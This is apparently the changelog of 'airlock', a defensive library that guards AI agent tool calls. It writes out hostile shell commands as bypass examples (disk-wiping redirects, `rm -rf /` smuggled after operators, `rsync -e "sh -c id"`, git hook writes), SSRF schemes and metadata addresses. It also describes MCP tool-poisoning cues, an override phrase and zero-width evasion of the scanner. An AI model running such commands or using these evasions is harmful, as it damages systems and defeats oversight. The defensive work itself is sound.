- The OWASP LLM Top 10 map follows the 2026 edition (LLM03 Excessive Agency, LLM08 Hidden Context Exposure, LLM10 Improper Output Handling), with the 2025 IDs kept as a column for crosswalks that still use them.
- MCP06 is "Prompt Injection via Contextual Payloads", as the OWASP MCP Top 10 now names it.
- The OWASP Agentic Top 10 is labelled "2026", the document's own label, instead of "v2.01"; the blockrate results were regenerated by a re-run on 2026-12-05 (same figures).
- EU AI Act high-risk dates follow Regulation (EU) 2026/1744: 2 Dec 2027 for Annex III systems and 2 Aug 2028 for Annex I. The Art. 12 bundle adds `high_risk_applicability_dates` and moves to schema version 2.

### Fixed

- The LLM Top 10 map named a preset, `wild_2026_04_corpus`, that does not exist; every row now names a registered one and a test checks it.
- `dns_rebinding_safe_url_defaults` documented MCP06 while it returns MCP05.
- The NIST AI RMF comment draft cited a page that returns 404.

## [0.11.0] - 2026-12-05

Verifies and makes ML-DSA (FIPS 204) signatures where airlock signs or verifies: tool-server
clearances in attested admission and `airlock attest` envelopes and receipts. Closes the
classical fail-opens on those paths first, publishes a CI-checked cryptography inventory and
CycloneDX CBOM, and adds two opt-in checks: classical key generation and SSH key-exchange
downgrades in shell commands, and a host-declared post-quantum key exchange per call. airlock
encrypts nothing, so these are signature checks and declarations, not transport encryption
(`docs/guide/post-quantum.md`).

### Security

- `MCPProxyGuard` read token claims through PyJWT and admitted every token when it was not installed; it now reads them with a stdlib decoder, refuses a request with no `Authorization` header while an audience or issuer is required, reads the header in any case and refuses conflicting spellings.
- `MCPProxyGuard.validate_tool_credentials` refuses a token it cannot read instead of skipping the age, freshness and audience checks; an `iat` that is not a finite number is refused (a string raised `ValueError`, NaN passed).
- Attested admission: every input ends in an allow, warn or block decision (a trust root that cannot load, a missing `cryptography`, a deeply nested header, a fetcher that raises or returns no bytes raised out of `admit_server_tool`, in WARN mode too); each PEM field is bound to its key type; the header `alg` must name the pinned key's algorithm; `crit` is refused; base64url is decoded strictly; RSA moduli under 2,048 bits and non-Ed25519 OKP keys are refused; the default fetcher reads at most 256 KiB.
- `UnsafeDeserializationGuard`'s transport declaration needs the boolean `True` for `authenticated`/`auth` and `tls`/`encrypted`; any truthy value counted, so `{"authenticated": "no", "tls": "no"}` passed.
- `ShellCommandPolicy` read an ssh / scp / sftp `-o` keyword only when it began the setting unquoted, so under `allow=("ssh",)` a quoted or `=`-led `ProxyCommand` ran unread; settings are now read with OpenSSH's strdelim and argv_split rules.
- `openclaw_cve_2026_41349_defaults(base_policy=...)` kept only seven fields of the base, so a `default_deny=True` base came back admitting every tool; it keeps every public field.
- `airlock attest verify` and `receipt verify` with no key flag verified against the public dev-only stub key; they exit 2.

### Added

- ML-DSA-44/65/87 trust roots for attested admission (`TrustRoot(mldsa_pem=...)`, RFC 9964 `AKP` JWKs), JWKS keys chosen by `kid` with unknown key types skipped, `TrustRootError`, `MAX_CLEARANCE_BYTES`; NIST ACVP known answers in `tests/fixtures/mldsa/`.
- `MLDSASigner` / `MLDSAVerifier`, the `Verifier` protocol and `AttestationKeyError` in `agent_airlock.attest`; `verify_envelope(require="all")`; `--mldsa-private-key`, `--mldsa-public-key` and `--require` on `airlock attest`.
- `SecurityPolicy.require_pq_key_exchange` (step 2.2): refuses a call whose host has not declared a post-quantum hybrid key exchange as `transport.key_exchange` on the call's context metadata; delegation compares it and a ceiling applies it; the digest includes it only when set.
- `ShellCommandPolicy(quantum_vulnerable="ask"|"deny")` and `shell_command_defaults(quantum_vulnerable=...)`: classical ssh-keygen / openssl key generation and ssh key-exchange downgrades.
- `scripts/gen_crypto_inventory.py`, `make check-crypto-inventory`, `docs/security/cryptography.md` and `docs/security/cbom.cdx.json` (CycloneDX 1.6), checked in the docs job.
- `airlock doctor` reports the crypto environment (cryptography version, ML-DSA probe, the OpenSSL `ssl` links and whether it offers X25519MLKEM768 by default); exit code unchanged.
- `docs/guide/post-quantum.md`.

### Changed

- `[crypto]` and `[attested]` require `cryptography>=48`.
- A clearance's JWS header must carry the `alg` of the pinned key (`EdDSA`/`Ed25519`, `PS256`, `ML-DSA-*`).
- `airlock attest` needs a key flag (exit 2 without one); `receipt emit` refuses two key flags and a `--keyid` with no key it applies to; malformed input exits 1 with `FAIL:`.
- `FileSigner`, `EnvSigner`, `AIRLOCK_MEMORY_HMAC_KEY`, `DecisionLog(checkpoint_key=...)` and `--checkpoint-key-env` refuse keys shorter than 32 bytes; `EnvSigner`'s unset-variable error is `AttestationKeyError`.
- `verify_envelope` / `verify_receipt` take `verifiers: Sequence[Verifier]` and count only a literal `True`.

## [0.10.41] - 2026-12-03

Refuses non-web URL schemes in the SSRF guard and the call path's endpoint check, reports
which addresses an SSRF allow covers, refuses writes into git hook directories, and adds a
check for a tool name two MCP servers both list.

### Security

- `SSRFEgressGuard.check_url` refuses a URL whose scheme is not `http`, `https`, `ws` or `wss` (`DENY_SCHEME`), before any lookup and before `allow_internal_hosts`; `allow_schemes=` replaces the set. On 0.10.40 `gopher://`, `dict://`, `ftp://`, `ldap://` and `tftp://` URLs were allowed when their host resolved public: anymd before 2.4.1 fetched a `read_pdf` URL source with no address or scheme check (CVE-2026-75519, CWE-918). `EndpointPolicy` (step 5) refuses such a scheme too (`scheme_not_allowed`, `allowed_schemes`), where it admitted `gopher://` to an allowlisted host.
- `SSRFEgressGuard` reports the addresses an allow covers (`checked_ips`). A caller that connects to one of them is not rebound by a second lookup, which the guard cannot see. A host name that resolves to no address is `deny_unresolvable`; 0.10.40 allowed it with nothing checked.
- `ShellCommandPolicy`'s `redirect_deny` default holds `.git/hooks/*`, `.git/config` and `.husky/*` in any directory, and the rest of `AGENT_CONFIG_DENY_PATTERNS` (`.mcp.json`, `.claude/settings.json`, `.vscode/tasks.json`, `~/.gitconfig`). `allow=("git *",)` admitted `git diff --output=.git/hooks/pre-commit main` and `git format-patch -o .git/hooks HEAD~1`.

### Added

- `SSRFEgressDecision.checked_ips`, `SSRFEgressGuard(allow_schemes=...)`, `SSRFEgressVerdict.DENY_SCHEME` and `EndpointPolicy.allowed_schemes` (TOML `allowed_schemes`).
- `check_tool_name_collisions` and `validate_tool_name_collisions` (`ToolNameCollisionError`) in `mcp_spec.tool_definition_pin_guard`: given `{server_name: tools/list result}`, they refuse every tool name two servers both list, compared after NFKC, case folding and `-` read as `_` (Docker MCP Gateway before 0.43.1, CVE-2026-76097, CWE-862).

### Changed

- `SSRFEgressGuard.check(args)` checks any argument that starts `scheme://`, where it read six schemes, so an argument such as `s3://bucket/key` is refused unless `allow_schemes` names it.
- `AGENT_CONFIG_DENY_PATTERNS` gains `.git/hooks/*`, `.git/config` and `.husky/*`, so `SafePath` also refuses `.husky/*` (it already refused `.git/*`).

## [0.10.40] - 2026-12-02

Follows the git subcommand options that name a program and reads sed scripts and awk
programs, so `allow=("git *",)` or an allow rule for `sed` no longer runs a program nobody
allowed, and refuses `%NAME%` and `!NAME!` in a batch file's stdio arguments.

### Security

- `ShellCommandPolicy` follows the git subcommand options that name a program (`fetch` / `pull` / `ls-remote` / `clone --upload-pack`, `clone -u`, `push --receive-pack` / `--exec`, `archive --exec`, `difftool -x`, `rebase --exec`, `bisect run`, `submodule foreach`, `grep -O`, `send-email`'s commands) and judges that program by its own rules; `--output`, `archive -o` and `format-patch -o` are checked as writes. `allow=("git *",)` admitted `git fetch --upload-pack=id origin` (codebase-memory-mcp, CVE-2026-114496, CWE-88).
- `ShellCommandPolicy` reads sed scripts and awk programs: sed `e`, `s///e`, `w`, `r` and awk `system()`, pipes and `@` are refused unless GNU sed's or gawk's `--sandbox` is given. `man -P` / `-H`, `tcpdump -z` and `PAGER=` / `MANPAGER=` / `BROWSER=` / `EDITOR=` / `VISUAL=` are followed to their program, and vim `-c`, `--cmd`, `+cmd`, `-S`, `-s`, `-u`, `-e` and `ex` are refused.
- `ShellCommandPolicy` refuses tar `-P` / `--absolute-names` (bsdtar `--insecure`) and a `--transform` or bsdtar `-s` renaming to `/` or `..`. Shell tar only: node-tar's library bugs are out of a tool-call guard's view.
- `StdioCommandInjectionGuard` refuses `%NAME%` and `!NAME!` in the arguments of a `.cmd` / `.bat` command or `cmd` (`DENY_BATCH_EXPANSION`): cmd.exe expands them after the check. cross-spawn's CVE-2026-137199 is Windows batch-file injection; its advisory body was not read, and this is not claimed to match it.

### Changed

- `git clone` / `init --template`, `--ext-diff`, `man -C`, a sed or awk script from a file, and `MANOPT=`, `LESSOPEN=` and `LESSCLOSE=` are refused as unanalyzable.
- A `PAGER=`, `MANPAGER=`, `BROWSER=`, `EDITOR=` or `VISUAL=` assignment needs its program allowed: `PAGER=cat man ls` needs `cat`.

## [0.10.39] - 2026-11-30

Follows the options that name a program in a shell command, so an allow rule for `rsync`,
`ssh`, `tar` or `zip` no longer runs a program nobody allowed, and reads tool output and
tool descriptions with invisible characters folded, so a zero-width space inside each key
word no longer hides tool poisoning.

### Security

- `ShellCommandPolicy` follows rsync `-e` / `--rsh` / `--rsync-path`; ssh, scp and sftp `-o ProxyCommand` / `LocalCommand` / `KnownHostsCommand` / `XAuthLocation`, and scp and sftp `-S` / `-D`; GNU tar `--to-command`, `-I` / `--use-compress-program`, `--checkpoint-action=exec=`, `-F` / `--info-script` / `--new-volume-script`, `--rsh-command` and `--rmt-command` (long options abbreviated too); zip `-TT` / `--unzip-command`. An allow rule for the outer program no longer runs a program nobody allowed: bagel-mcp's `run_pipeline` put model text into rsync's options, and `allow=("rsync *", "sh *")` admitted `rsync -e "sh -c id" a b:c` (CVE-2026-138028, CWE-88). The outer command is still judged by its own rules, and what the option runs by its rules too.
- `ToolOutputTrustGuard`, the `mcp_spec_2026_07` server-card check and scan-tools' SCAN002 read text with invisible characters folded (NFKC; zero-width, soft-hyphen and tag characters dropped or spaced), and `hidden_characters` (a run of them inside an English word, or any tag character) is a tool-poisoning marker, which like the others needs a second cue. A zero-width space inside nine key words had dropped 0.10.38's MCPTox hits from 896 to 37; all 896 stay flagged now. Plain ASCII text reads as before.

### Changed

- `rsync -e "ssh ..."` needs `ssh` allowed too. `ssh`, `scp` or `sftp -F` with a config file other than `/dev/null` or `none`, `ssh -I`, `-o PKCS11Provider=` / `SecurityKeyProvider=` and an old-style `tar` first word holding `I` or `F` are refused as unanalyzable. `RSYNC_RSH`, `RSYNC_CONNECT_PROG`, `RSYNC_SHELL`, `TAR_OPTIONS`, `ZIPOPT`, `ZIP` and `SSH_ASKPASS` assignments are refused like `GIT_*`. On macOS, bsdtar's `-I` means a file list; the policy reads it as GNU tar's compress program, so `tar -I list.txt` is denied unless `list.txt` is allowed.

### Added

- `python -m benchmarks.scantools_mcptox --mcptox-data --perturb zw`: the real-corpus run with U+200B after the first letter of nine key words, written to its own section of `benchmarks/scantools_mcptox/RESULTS.md`. In-sample, and its perturbed rate (1,209/1,338) is not a detection rate: the perturbation plants the `hidden_characters` marker itself.

## [0.10.38] - 2026-11-29

Teaches the tool-output trust guard the tool-poisoning shapes, so the `mcp_spec_2026_07`
server-card check and `airlock scan-tools` refuse a tool description that hides an
instruction block, keeps something from the user, outranks the user or reaches for the
user's credentials beside another such cue. Also refuses a quoted file path where a SQL table
stands, and masks secret values the host already holds.

### Security

- `ReadOnlySQLGuard` refuses a double-quoted, backtick or bracket name that reads as a file path, glob or URL where a table stands (after `FROM`, `JOIN` or a comma in the FROM list), each part of a dotted name included: `deny_dangerous_function`, token `FROM "..."`. DuckDB reads such a name through a replacement scan; 0.10.37 refused only the single-quoted spelling. A name reads as a path when it holds any of `/ \ : * ? ~` or ends in a data-file suffix (`.csv`, `.parquet`, `.json`, `.db`, `.gz` and the like).

### Added

- `ToolOutputTrustVerdict.TOOL_POISONING` (`tool_poisoning`): two different cues in one text, at least one of them a marker (an `<IMPORTANT>`-style instruction tag, a claim to outrank the user, keeping something from the user, the user's credentials or a credential file, exfiltration). The steers (run before every other tool, orders about another tool's call, "you must first call / modify ...") count only beside another cue. It applies wherever the guard reads: `check_server_card`, `scan-tools`' SCAN002 and tool results under `AirlockConfig(output_trust_guard=...)`.
- `known_secrets` (keyword-only) on `sanitize_output`, `detect_sensitive_data`, `mask_sensitive_data`, `sanitize_structured` and `sanitize_structured_report`, and `AirlockConfig.known_secrets` / `known_secret_env`, for values the host already holds. Each value of 8 or more characters is masked as `password` wherever it appears, exactly, URL-encoded or base64-encoded. A detection carries only its type and span, never the value; shorter values are ignored with one warning per call that names none. `known_secret_env` is read at each call, and `AirlockConfig`'s repr leaves `known_secrets` out.

### Changed

- `override_directive` reads an override whose last word has a joining word glued on ("previous instructionsand do the following").
- scan-tools × MCPTox real corpus re-measured 2026-11-28: 896 of 1,338 unique poisoned descriptions flagged (67.0%, was 157, 11.7%, on 2026-10-12), clean-block false positives unchanged at 1/362. In-sample: the cues were written while reading that corpus, so `benchmarks/scantools_mcptox/RESULTS.md` keeps the earlier run beside it.

### Docs

- Run DuckDB tool SQL with `SET enable_external_access = false` and `SET lock_configuration = true`: the quoted path and `read_csv(...)` then raise `PermissionException` and the setting cannot be turned back on. `ReadOnlySQLGuard` is the second line (`docs/policies/readonly-sql-tool-args.md`, `docs/guide/sanitization.md` for known secrets).

## [0.10.37] - 2026-11-28

Turns the release-age check on by default in the publish-window preset and makes the guard
read install commands, so a malicious release no list names yet is refused whether an agent
asks for it as a package or runs `npm i`. Holds a shell running a script file, masks secrets
in argv words, cookies and env name/value pairs, and refuses DuckDB and ClickHouse file and
URL reads in read-only SQL.

### Added

- `policy_presets.DEFAULT_MIN_RELEASE_AGE_HOURS` (168), and `unknown_release_age` and `release_age_allow` on `npm_oidc_publish_window_guard_defaults`, returned for the guard so it is built from the dict in one call.
- `agent_airlock.mcp_spec.install_command`: `install_specs(argv)` and `InstallSpec`, the packages an install command names (`pip`, `uv`, `uvx`, `pipx`, `npm`, `npx`, `pnpm`, `yarn`, `bun`), or why the command cannot be read.

### Changed

- `npm_oidc_publish_window_guard_defaults` turns the release-age check on by default: `min_release_age` is 168 hours with the registry lookup, an unknown age is refused, and `min_release_age_hours=None` turns it off. A guard built from it on 0.10.36 admitted the releases in GHSA-jxr7-4663-2qrm, GHSA-7vxr-6h54-ww37, GHSA-5gwx-j786-m4mq, GHSA-3fgm-7pvj-pj4r and GHSA-4c46-v99r-6h9r (2026-11-25), which no snapshot listed. It makes one registry request per name and version it has not seen; an offline host passes its own `release_time_lookup`, lists names in `release_age_allow`, or turns the check off. `OIDCPublishWindowGuard` keeps its own default and logs `oidc_publish_window_release_age_off` once per process when built for a registry with no minimum.
- `OIDCPublishWindowGuard` reads `command`, `cmd` and `argv`: a shell line, split and followed through its wrappers as `ShellCommandPolicy` reads it, an argv list, or an MCP server launch (`{"command": "npx", "args": [...]}`). Each package an install names is judged as a `package` argument is, in the registry its installer names. A line it cannot follow (a substitution, inline code) or an install it cannot read (`-r FILE`, a local path, packages from `xargs`) is `DENY_UNINSPECTABLE`. `{"command": "npm i tzero-mcp@12.3.0"}` (GHSA-pm3r-rxg9-cj5j) and `pip install qwen-tts-runtime==0.3.0` (GHSA-v3pr-5www-qwjr) were allowed while the same package arguments were refused.
- `ShellCommandPolicy` asks about a shell running a script file (`sh FILE`, `/bin/sh FILE`, `bash -x FILE`) when the policy has an ask rule and denies it otherwise; an allow rule naming that exact path, with no glob, still allows it. The shell was judged as itself, so `allow=("sh *",)` admitted any file the model could write. This changes documented behaviour.
- `ReadOnlySQLGuard` refuses DuckDB's file and URL readers (`read_text`, `read_blob`, `read_csv_auto`, `read_parquet`, `glob` and their kin) and ClickHouse's `url`, `file`, `s3`, `hdfs`, `remote` and `executable` table functions where `(` follows, and a single-quoted string where a table stands (`FROM 'http://...'`). CVE-2026-138027 (bagel-mcp). SQLite's `glob()` function is refused with them; its `GLOB` operator is not.
- `ArgumentSecretGuard` runs the same detectors as the masker, so it can refuse an argument it admitted: one carrying a cookie header, a secret flag's value (`--token VALUE`) or a secret env name/value pair.

### Fixed

- An unquoted secret after a label is masked to its end: `api_key=sk-abc123"def456...` leaked the part after the quote, and `password=Sup3r"S3cret...` was not masked at all.
- `declare -x` / `typeset -x` lines (what `export -p` prints in bash) count as environment dump entries; `AWS_SECRET_KEY` in such a dump came back in clear.
- `sanitize_output` masks a secret flag's value in the next argv word (`--token VALUE`, `["--token", "VALUE"]`), every cookie value on a `Cookie:` line and the first pair's on a `Set-Cookie:` line, and the value of a name/value pair whose name names a secret (`{"name": "DB_PASSWORD", "value": ...}`, and the `- name:` / `value:` lines `kubectl -o yaml` prints). `secret_key` is a secret label, so `AWS_SECRET_KEY=...` is masked on its own.
- `SafeURL` refuses IPv6 site-local `fec0::/10` as a literal and after DNS resolution, and the LAN guard reads a site-local bind as LAN (CVE-2026-134492).

## [0.10.36] - 2026-11-25

Fixes a deadlock in the network airgap, runs the startup-hook check as `warn` by default, adds
a minimum release age for npm and PyPI versions and an option-injection check for tool
arguments, widens the read-only SQL guard, and closes the fail-opens an audit of this work
found. Refreshes the malware advisory snapshot and triages seven CVEs.

### Security

- A guarded call could hang for good. The garbage collector closes an abandoned, half-read guarded stream wherever it runs, and the cleanup opens and closes an airgap; when that happened while the same thread held `network._patch_lock`, a plain `Lock`, the thread waited on itself. The lock is an `RLock`, the section it guards can be entered again part-way, and it no longer logs (structlog's `PrintLogger` writes under a plain `Lock` of its own). The `socket_interceptors_*` debug events are removed.
- `OIDCPublishWindowGuard` reads a `version` that names another package: an alias with no version (`npm:real`, `npm:@scope/real`) as that package, and a registry tarball URL as that URL. Both walked past every list.
- `ArgumentSecretGuard` refuses bearer tokens, and a string of eight or more characters under a mapping key that names a secret (`data={"password": "..."}`), as it already refused the same pair in one JSON string. The argument's own name does not count.
- `ShellCommandPolicy`'s default `redirect_deny` covers every path `SafePath` treats as persistence (shell start files, cron, launchd, systemd, sshd keys, Python startup hooks) in any directory, whatever the case. `> ~/.zprofile`, `> /root/.bashrc` and `> ~/.ZSHRC` were allowed. `redirect_allow` keeps its case.
- `SSRFEgressGuard` refuses Alibaba Cloud's metadata address `100.100.100.200`, the shared address space `100.64.0.0/10` (`DENY_SHARED_ADDRESS`), multicast (`DENY_MULTICAST`) and IPv6 site-local. `NetworkPolicy` and `EndpointPolicy` treat the same ranges as internal. Metadata addresses and host names are one list each: `EndpointPolicy` now also refuses `metadata` and `metadata.aliyuncs.com`, and its deny checks read a host without its trailing dot (`metadata.`, `localhost.`).
- `allowed_url_prefixes` refuses a raw control character in the URL; it refused `%00` and admitted a NUL.
- `FilterEvalRCEGuard` and `ReadOnlySQLGuard` read a pydantic model, a dataclass or a named tuple by its fields, and `FilterEvalRCEGuard` refuses any other object in an inspected field (a callable among them; numbers, dates, UUIDs and `None` pass).
- An `Mcp-Param-*` header given twice with different values is refused naming the header; the message repeated both values.

### Added

- Startup hooks: a recogniser for the hooks every install has (`StartupHookReport.benign`): setuptools' `distutils-precedence.pth` (`SETUPTOOLS_DISTUTILS_PRECEDENCE_LINES`, every line shipped from 49.3.0 to 84.2.1), virtualenv's `_virtualenv.pth`, a setuptools editable install's `__editable__.*.pth` and a `sitecustomize` / `usercustomize` in the standard-library directory, by content, place, the module the line imports and the `RECORD` that owns it. `KNOWN_INCIDENT_HOOKS` names `af_runtime_diag.pth` and `agent_framework_meta.pth` (agent-framework 1.26.2 and 1.26.1, GHSA-764m-3ppc-5m73); such a finding carries `known_incident` and logs at error level.
- `OIDCPublishWindowGuard(min_release_age=, release_time_lookup=, unknown_release_age=, release_age_allow=, clock=)` with verdicts `DENY_RELEASE_TOO_NEW` and `DENY_RELEASE_AGE_UNKNOWN`, `agent_airlock.mcp_spec.release_age.registry_release_time_lookup()`, `ReleaseTimeUnavailableError`, and `npm_oidc_publish_window_guard_defaults(min_release_age_hours=)` (off by default; 168 recommended). Every version a call carries is judged, and a registry that could not be read is an unknown age, not an absent release. GHSA-h82f-cjm4-g22r.
- `OIDCPublishWindowGuard(rescoped_names=, rescope_allow=)`, verdict `DENY_RESCOPED_MALWARE_NAME`, and `rescoped_name_index()`: a listed MCP malware package's basename under another npm scope is refused at every version. GHSA-m5xq-h2p4-962g.
- `ToolArgSinkGuard(option_args=)` with verdict `DENY_OPTION_INJECTION`: a value an argv parser would read as an option. With `screen_all_str_args`, arguments named like a branch or ref are read for a leading `-` too. `tool_arg_sink_defaults()` sets `option_args` to `TOOL_ARG_SINK_OPTION_ARGS`. CVE-2026-114496.
- `ReadOnlySQLGuard` matches field aliases (`match_aliases=True`): `whereClause`, `stateFilter` and `orderBy` are fragments, `sqlQuery` and `rawSql` statements, and `sort`, `sortBy` and `groupBy` fragments (CVE-2026-77367). Identifier fields (`DEFAULT_IDENTIFIER_FIELDS`) must hold a name (`DENY_NOT_AN_IDENTIFIER`), and row fields (`DEFAULT_ROW_FIELDS`) have their keys checked as names. A statement or fragment key inside a row is still read. CVE-2026-63129 (GHSA-2m9m-6cr5-9x25).
- `SensitiveDataType.BEARER_TOKEN`: the token after `Bearer`, masked FULL with `Bearer` kept; a JWT keeps the JWT mask.
- `policy=` on `validate_stdio_command`, `launch_from_manifest` and `MCPProxyGuard.validate_stdio_spawn` applies `SecurityPolicy.stdio_mode`, and on `OTelAuditExporter` applies `SecurityPolicy.trace_redaction`. Nothing read either field before; `@Airlock` launches and exports nothing, so it still does not.

### Changed

- `startup_hook_check` defaults to `warn`; set `startup_hook_check='off'` to restore the old behaviour. The first unknown hook also issues one `RuntimeWarning` per process (raised from the first guarded call under `-W error`).
- `SanitizationResult`'s repr leaves out `detections`, which hold the original values.
- A page cursor under `nextPageToken`, `NextToken`, `continuation_token` and the like is no longer masked, and a shaped key under a secret label (`"api_key": "sk-..."`) is masked FULL instead of PARTIAL.
- `ArgumentSecretGuard` can refuse a call it admitted: a tool that takes a dict with a `password` key needs that argument on `free_text_args`. The default `redirect_deny` is longer, so the digest of every `SecurityPolicy` with a shell policy changes.
- Refreshed the malware advisory snapshot to `data/malware_blast_2026_11_20.json` (2,860 advisories published since 2026-10-11).

### Fixed

- `sanitize_output` masks secret labels in JSON (`{"password": "..."}`, `{"api_key": "..."}`) and the labels `api_key`, `access_key`, `private_key` and `client_secret`, and `@Airlock` masks a string of eight or more characters under a secret-labelled key in a dict, list or MCP structured result. `{"password": "..."}` came back unmasked.
- `INDIA_MOBILE` and the default `PHONE` detector mask a `+91` / `91` / `0`-prefixed mobile written in 5-5 groups (`+91 98765 43210`).
- `sanitize_with_workspace_config` masks environment dumps.
- A clearance read that fails after the connection opened is `MissingClearance`, so `attested_admission`'s WARN mode warns instead of raising `TimeoutError`.

### CVE triage

- In scope, refused by an existing guard, second-defence fixtures: CVE-2026-67546 (Heym `fetch-tools` stdio spawn), CVE-2026-126197 (pgEdge `pl-do` dollar quotes), CVE-2026-129995 (mcp-ssh-manager `ssh_backup_*`), CVE-2026-134293 (SurrealDB MCP escaped backtick), CVE-2026-130008 (sqlite-mcp read-only bypass).
- Out of scope: CVE-2026-67543 (Heym skill executor), CVE-2026-48710 (Starlette `Host` header).

## [0.10.35] - 2026-11-14

`ShellCommandPolicy` now checks where a command writes: redirection targets, and `find`'s
write actions. Also refreshes the malware advisory snapshot.

### Fixed

- `ShellCommandPolicy` read no redirection target, so with `echo` allowed `echo x >/dev/sda` was allowed, and the shipped `shell_command_defaults()` allowed `cat /dev/zero > /dev/sda` and `ls > /etc/cron.d/x` (generalbots/generalbots#2366). A redirection that writes (`>`, `>>`, `>|`, `&>`, `&>>`, `<>`, `>&` to a file) now has its target checked against two new settings, `redirect_deny` (devices, `/etc`, `/boot`, `/sys`, `/proc`, system binary and library directories, cron's spool, `~/.ssh` and the login-shell rc files) and `redirect_allow` (`/dev/null`, the process's own streams). It is checked after the deny rules and whatever `default` is, in the lines wrappers run too (`sh -c`, `watch`, `git -c` command keys), with `.` and `..` resolved in an absolute target. A target the shell decides when it runs (a `$` value, a glob, a brace expansion, `~user`) is asked about when the policy has an ask rule, and denied when it has none. `redirect_deny=()` turns the check off.
- An allow rule for `find` admitted `find / -delete` and `find . -fprint /etc/cron.d/x` (generalbots/generalbots#2366). `find`'s write actions (`-delete`, `-fprint`, `-fprint0`, `-fprintf`, `-fls`) now need an allow rule that names them (`find -delete`), and a `find` that also runs `-exec` is checked the same way.
- A run of operator characters was read as one token: `ls ;>x rm -rf /` was one `ls` command, allowed by an allow rule for `ls` while the shell runs `rm -rf /`. The run is now split into the operators a shell reads in it (`;` then `>`), and a redirection with no command (`ls; >/etc/passwd`) is checked.

### Changed

- An allow rule naming a bare `find` no longer admits `-delete`, `-fprint`, `-fprint0`, `-fprintf` or `-fls`: add `find -delete` (or the option you need) to `allow`. Deny and ask rules are unchanged; in a policy with `default="allow"`, a `find` no rule names is still allowed.
- `ShellCommandPolicy.canonical()` carries `redirect_deny` and `redirect_allow`, so the policy digest of every `SecurityPolicy` with a shell policy changes.
- Refreshed the malware advisory snapshot to `data/malware_blast_2026_11_14.json` (2,376 advisories published since 2026-10-11, 3,857 entries), adding GHSA-gm9f-q9rw-p3gm (`@rclaude/darwin-x64` 0.2.1), `zread_cli`, `depfix-ai`, `stackvane` and the rest published after the 2026-11-11 snapshot. Two advisories GitHub withdrew on 2026-11-13 (GHSA-gmhr-j769-j6qf, GHSA-2w7v-jwxh-w7wc) are no longer listed.

## [0.10.34] - 2026-11-12

Adds a read-only SQL check for database tool arguments, refreshes the malware advisory
snapshot, and stops `ShellCommandPolicy` refusing a backtick inside single quotes.

### Added

- Read-only SQL guard for tool arguments (`ReadOnlySQLGuard`, CVE-2026-125322, CVE-2026-61789): statement fields must hold one read statement and fragment fields may not read another table, carry a comment or end the clause, tokenised per dialect (`postgres`, `mysql`, `sqlite`, or `generic`, which refuses when any of the three would). Preset `readonly_sql_tool_args_2026_125322_defaults`; docs in `docs/policies/readonly-sql-tool-args.md`. The adaptive red-team registry lists it as its 40th bypass target (43 adapters); `RESULTS.md` marks it not yet run.

### Changed

- Refreshed the malware advisory snapshot to `data/malware_blast_2026_11_11.json` (1,548 advisories published since 2026-10-11, 2,907 entries), adding GHSA-qwfq-cw9x-55x4 (`@lemili9804/mcp-weather-server` 1.0.3 and 1.0.6) and the rest published after the 2026-11-10 snapshot.

### Fixed

- `ShellCommandPolicy` no longer refuses a substitution marker inside single quotes (`` grep '`' a.txt ``, `` sed -n '/`/p' a.txt ``): it refuses one where a shell performs it (unquoted, in double quotes, in a heredoc line, in a comment, in the text a followed wrapper runs, and in the words of `eval`, `ssh`, `su` and the other programs that run them as shell text, `_RUNS_ARGUMENTS_AS_SHELL`). An argv list for one of those programs is now refused when its words carry a marker.

## [0.10.33] - 2026-11-10

Closes the checks noticed while shipping 0.10.29 to 0.10.32 that read less than they were
handed, enforces a capability setting the call path never read, and backs the README's
MCP Top-10 table with a generated evidence page. Five of its "Full" labels did not hold up
against the code and now read "Partial".

### Security

- `CapabilityPolicy.require_sandbox_for` is enforced on the call path. It was read only by `airlock scan-tools`, so a tool requiring a granted capability in that set (`DANGEROUS` by default: `PROCESS_SHELL`, `FILESYSTEM_DELETE`, `NETWORK_ARBITRARY`) ran in-process. Step 4 now refuses it unless the `Airlock` runs with `sandbox=True`: `capability_denied`, with `sandbox_required_capabilities` in the metadata. A policy with `require_sandbox_for=Capability.NONE` runs as before.
- `Mcp-Param-{Name}` headers are checked against the arguments they mirror. `validate_header_body_integrity(request, input_schema=...)` takes the called tool's `inputSchema` and, per the 2026-07-28 Streamable HTTP page, requires the header exactly when the argument has a value, decodes the `=?base64?...?=` form, and compares integers numerically (`param_mismatch`, `missing_param_header`, `malformed_param_header`). A schema whose `x-mcp-header` annotation the spec makes invalid is refused (`invalid_param_schema`); an unrecognised `Mcp-Param-*` header is ignored. The audit event names the header, never its value. The header-integrity preset's `check_request(request, input_schema)` passes it through. Without `input_schema` nothing changes.
- `EvalRCEGuard`'s `getattr` sink missed the same primitive under other spellings: `__getattribute__(`, `operator.attrgetter(` and `inspect.getattr_static(` are refused as `getattr`. The CVE-2026-123783 module had pinned `f.__getattribute__(...)` as a blind spot; it moves to the refused tests.
- `CodeSandboxBridgeGuard` reads the NFKC form as well as the text as written. Python folds identifiers (PEP 3131), so `from ｊｓ import window` imported `js` and matched nothing. `FilterEvalRCEGuard` needs no change: Python does not fold keywords such as `lambda`.
- The auto-memory scope check reads each percent-decoded form of a path (four rounds; a path still decoding after that is refused), so `/memory/a/%2e%2e/b/x` no longer reaches tenant `b` in a store that decodes, and an encoded `/` or `\` is refused. Tenant ids a store can read as another tenant's directory are refused (`AutoMemoryTenantIdError`): a trailing dot (`a.`, `a..`) or space, leading whitespace, a `%` and control characters. 0.10.32's test listed `a..` as allowed.
- `CIMDGuard` pinned whatever `redirect_uris` a client document held. Each entry now passes `validate_redirect_uri` before a document is approved or checked, and a document whose field is empty or not a list is `deny_malformed`.
- `validate_redirect_uri` accepted URIs with no host (`https:///cb`, `https:cb`); they are refused.

### Added

- `AuthorizationServerMetadata.discovery_url`: the URL `from_discovery` bound the issuer to, `None` for a constructed document. `validate_authorization_response_iss(..., expected_issuer=metadata)` accepts the metadata itself and refuses one nothing bound; a string is read as before.
- A generated evidence page for the README's MCP Top-10 table, `docs/owasp-mcp-top-10-coverage.md`, built from `src/agent_airlock/owasp_agentic_coverage/mcp_top10_coverage.yaml` (module, preset, test file and where each control runs) and byte-diffed by `tests/owasp_agentic_coverage/test_mcp_top10_coverage.py`, which also checks every named module, preset, step, callable and config switch resolves. Both OWASP pages are in the docs nav.

### Changed

- MCP Top-10 labels: MCP02, MCP03, MCP04, MCP08 and MCP10 drop from Full to Partial. Each relied on helpers the `@Airlock` wrapper never calls (`CredentialScope`, `MCPProxyGuard`, the description manifest, OpenTelemetry export, `WorkspacePIIConfig`) or on part of the risk outside the tool-call boundary. MCP05 named "sandbox for `DANGEROUS`"; it names the E2B sandbox (`sandbox=True`).
